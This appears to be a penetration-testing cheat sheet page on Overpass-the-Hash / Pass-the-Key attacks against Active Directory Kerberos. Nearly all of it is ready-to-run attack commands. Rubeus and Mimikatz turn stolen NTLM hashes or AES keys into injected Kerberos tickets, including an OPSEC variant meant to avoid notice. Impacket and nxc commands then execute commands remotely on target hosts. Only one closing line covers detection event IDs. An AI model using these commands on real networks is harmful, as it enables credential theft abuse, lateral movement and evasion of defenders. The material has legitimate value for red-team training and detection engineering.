# Overpass-the-Hash / Pass-the-Key (OPtH)

Use an NTLM hash (RC4) or Kerberos key (AES-128 / AES-256) to request a **real Kerberos TGT** from the KDC (`AS-REQ` / `AS-REP`), turning an NTLM hash into clean Kerberos authentication.

---

## Why OPtH > PtH
- Works even when NTLM is restricted (or for `Protected Users` if using AES-256).
- Blends in as normal Kerberos traffic instead of suspicious NTLM Type 3 logons.

{% tabs %}
{% tab title="Windows (Rubeus / Mimikatz)" %}
```cmd
# Rubeus: Request TGT with AES256 key and inject into current session
Rubeus.exe asktgt /user:<USER> /domain:<DOMAIN> /aes256:<AES256_KEY> /ptt

# Rubeus OPSEC: Spawn sacrificial NetOnly process + /opsec flag
Rubeus.exe asktgt /user:<USER> /domain:<DOMAIN> /aes256:<AES256_KEY> /opsec /createnetonly:C:\Windows\System32\cmd.exe /show /ptt
```
```text
# Mimikatz / SafetyKatz
sekurlsa::pth /user:<USER> /domain:<DOMAIN> /aes256:<AES256_KEY> /run:cmd.exe
```
{% endtab %}
{% tab title="Linux (Impacket)" %}
```bash
# Request .ccache TGT using AES256 key (or -hashes :<NTLM_HASH> for RC4)
impacket-getTGT <DOMAIN>/<USER> -aesKey <AES256_KEY> -dc-ip <DC_IP>
export KRB5CCNAME=<USER>.ccache

# Authenticate with Kerberos (-k -no-pass) using FQDN
impacket-wmiexec <DOMAIN>/<USER>@<TARGET> -k -no-pass
nxc smb <TARGET> -u '<USER>' -d <DOMAIN> --use-kcache -x "whoami"
```
{% endtab %}
{% endtabs %}

**Detection:** Event ID `4648` (explicit credentials) on local host when spawning `runas /netonly`, `4768` on DC (`0x17` RC4 encryption if using NT hash instead of AES-256 `0x12`).

